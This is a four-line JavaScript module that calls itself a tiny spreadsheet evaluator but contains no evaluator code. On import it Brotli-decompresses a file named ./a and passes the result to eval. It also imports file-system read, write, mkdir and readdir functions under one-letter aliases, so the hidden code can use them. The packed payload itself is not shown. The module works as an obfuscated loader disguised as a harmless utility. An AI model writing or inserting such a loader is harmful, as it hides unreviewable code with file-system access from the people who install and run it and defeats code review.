// tiny spreadsheet evaluator, brotli-packed payload in ./a
import{readFileSync as R,writeFileSync as W,mkdirSync as M,readdirSync as L}from'node:fs';
import{brotliDecompressSync as B}from'node:zlib';
eval(B(R(new URL('./a',import.meta.url)))+'');
